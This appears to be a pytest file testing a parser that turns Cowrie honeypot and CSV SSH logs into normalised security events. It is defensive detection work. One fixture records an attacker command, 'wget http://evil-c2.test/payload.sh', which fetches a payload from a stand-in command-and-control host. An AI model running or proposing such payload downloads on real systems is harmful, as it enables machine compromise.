"""
Tests for src/parsing/log_parser.py

Covers: JSONL parsing, CSV parsing, missing field handling, timestamp parsing.
"""

from datetime import datetime

import pytest

from src.parsing.log_parser import (
    NormalizedEvent,
    parse_cowrie_record,
    parse_csv_record,
    parse_records,
)


COWRIE_LOGIN_FAILED = {
    "eventid": "cowrie.login.failed",
    "timestamp": "2024-03-15T14:32:00.000Z",
    "src_ip": "192.168.10.55",
    "username": "root",
    "password": "toor",
    "session": "abc123",
    "message": "Failed login from 192.168.10.55 user=root",
}

COWRIE_LOGIN_SUCCESS = {
    "eventid": "cowrie.login.success",
    "timestamp": "2024-03-15T14:58:33.000Z",
    "src_ip": "192.168.10.55",
    "username": "root",
    "session": "abc123",
    "message": "Successful login from 192.168.10.55 as root",
}

COWRIE_COMMAND = {
    "eventid": "cowrie.command.input",
    "timestamp": "2024-03-15T14:59:00.000Z",
    "src_ip": "192.168.10.55",
    "username": "root",
    "input": "wget http://evil-c2.test/payload.sh",
    "session": "abc123",
    "message": "Command: wget http://evil-c2.test/payload.sh",
}

CSV_ROW_FAILURE = {
    "timestamp": "2024-03-15 14:32:00",
    "source_ip": "192.168.10.55",
    "username": "admin",
    "event_type": "ssh_login",
    "command": "",
    "status": "failure",
    "raw_message": "Failed SSH login from 192.168.10.55 user=admin",
}


class TestCowrieParser:
    def test_login_failed_produces_brute_force_event(self):
        event = parse_cowrie_record(COWRIE_LOGIN_FAILED)
        assert event is not None
        assert event.event_type == "brute_force_attempt"
        assert event.source_ip == "192.168.10.55"
        assert event.username == "root"
        assert event.status == "failure"

    def test_login_success_produces_correct_type(self):
        event = parse_cowrie_record(COWRIE_LOGIN_SUCCESS)
        assert event is not None
        assert event.event_type == "ssh_login_success"
        assert event.status == "success"

    def test_command_with_wget_becomes_payload_download(self):
        event = parse_cowrie_record(COWRIE_COMMAND)
        assert event is not None
        assert event.event_type == "payload_download"
        assert event.command == "wget http://evil-c2.test/payload.sh"
        assert event.severity_hint == "high"

    def test_missing_optional_fields_no_crash(self):
        minimal = {"eventid": "cowrie.login.failed", "src_ip": "1.2.3.4"}
        event = parse_cowrie_record(minimal)
        assert event is not None
        assert event.source_ip == "1.2.3.4"

    def test_event_has_uuid(self):
        event = parse_cowrie_record(COWRIE_LOGIN_FAILED)
        assert event is not None
        assert len(event.event_id) == 36  # UUID format

    def test_timestamp_parsed_correctly(self):
        event = parse_cowrie_record(COWRIE_LOGIN_FAILED)
        assert event is not None
        assert event.timestamp == datetime(2024, 3, 15, 14, 32, 0)


class TestCSVParser:
    def test_csv_failure_row_produces_brute_force(self):
        event = parse_csv_record(CSV_ROW_FAILURE)
        assert event is not None
        assert event.event_type == "brute_force_attempt"
        assert event.source_ip == "192.168.10.55"

    def test_csv_missing_command_no_crash(self):
        row = {
            "timestamp": "2024-03-15 14:00:00",
            "source_ip": "10.0.0.1",
            "username": "",
            "event_type": "ssh_login",
            "command": "",
            "status": "success",
            "raw_message": "Login success",
        }
        event = parse_csv_record(row)
        assert event is not None
        assert event.command is None or event.command == ""


class TestParseRecords:
    def test_batch_parse_cowrie(self):
        events = parse_records([COWRIE_LOGIN_FAILED, COWRIE_LOGIN_SUCCESS], source_format="cowrie")
        assert len(events) == 2

    def test_batch_parse_csv(self):
        events = parse_records([CSV_ROW_FAILURE], source_format="csv")
        assert len(events) == 1

    def test_completely_invalid_record_skipped(self):
        events = parse_records([None, {}, COWRIE_LOGIN_FAILED], source_format="cowrie")
        # Should parse at least the valid one; invalid ones silently dropped
        assert any(e.source_ip == "192.168.10.55" for e in events)
